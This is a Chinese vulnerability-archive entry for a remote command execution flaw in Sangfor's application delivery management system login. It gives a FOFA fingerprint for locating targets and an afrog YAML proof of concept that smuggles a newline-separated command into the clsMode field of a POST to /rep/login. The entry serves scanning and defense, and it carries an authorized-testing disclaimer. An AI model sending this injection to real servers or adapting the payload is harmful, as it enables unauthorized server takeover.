---
title: 'sangfor-login-rce: 深信服 应用交付管理系统 login 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服 应用交付管理系统login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-login-rce.yaml
biupoc_url: https://poc.biu.life/ti/tjPUO1jsJRc9a0CT51m0hRqi4Y8zIBnAmkKwE_SpEhYMrHFceBvfk1aOIUVC38Sp8yP0Cse6wdAcTaQo-7_3aUtUvXJ-0G6Q3nlp240xcfr-V2KX97mc6SvcZQb1Ez9KkrnIYKC9Lx636cXzLA4T
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-login-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17666138.html
- https://cn-sec.com/archives/2118614.html
- https://blog.csdn.net/weixin_43981050/article/details/133383913
- https://zhuanlan.zhihu.com/p/658809553
- https://stack.chaitin.com/vuldb/detail/83c5821b-c9ad-41fe-963d-4b0c258195dd
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Flogin%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2121442.html
- https://qkl.seebug.org/vuldb/ssvid-99742
---

# sangfor-login-rce: 深信服 应用交付管理系统 login 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tjPUO1jsJRc9a0CT51m0hRqi4Y8zIBnAmkKwE_SpEhYMrHFceBvfk1aOIUVC38Sp8yP0Cse6wdAcTaQo-7_3aUtUvXJ-0G6Q3nlp240xcfr-V2KX97mc6SvcZQb1Ez9KkrnIYKC9Lx636cXzLA4T) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服 应用交付管理系统login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服 应用交付管理系统 login 存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，执行任意命令FOFA: fid="iaytNA57019/kADk8Nev7g=="

## PoC

```yaml
id: sangfor-login-rce

info:
  name: 深信服 应用交付管理系统 login 远程命令执行漏洞
  author: zan8in
  severity: high
  verified: true
  description: |
    深信服 应用交付管理系统 login 存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，执行任意命令
    FOFA: fid="iaytNA57019/kADk8Nev7g=="
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
  tags: sangfor,rce
  created: 2023/08/09

set:
  r1: randomLowercase(30)
rules:
  r0:
    request:
      method: POST
      path: /rep/login
      body: |
        clsMode=cls_mode_login%0Aecho+{{r1}}%0A&index=index&log_type=report&loginType=account&page=login&rnd=0&userID=admin&userPsw=123
    expression: response.status == 200 && response.body.bcontains(bytes(r1)) && response.body.bcontains(b'cluster_mode_other')
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-login-rce-深信服-应用交付管理系统-login-远程命令执行漏洞.yaml`](../../pocs/2025/2025_sangfor-login-rce-深信服-应用交付管理系统-login-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-login-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-login-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17666138.html
- https://cn-sec.com/archives/2118614.html
- https://blog.csdn.net/weixin_43981050/article/details/133383913
- https://zhuanlan.zhihu.com/p/658809553
- https://stack.chaitin.com/vuldb/detail/83c5821b-c9ad-41fe-963d-4b0c258195dd
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Flogin%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2121442.html
- https://qkl.seebug.org/vuldb/ssvid-99742
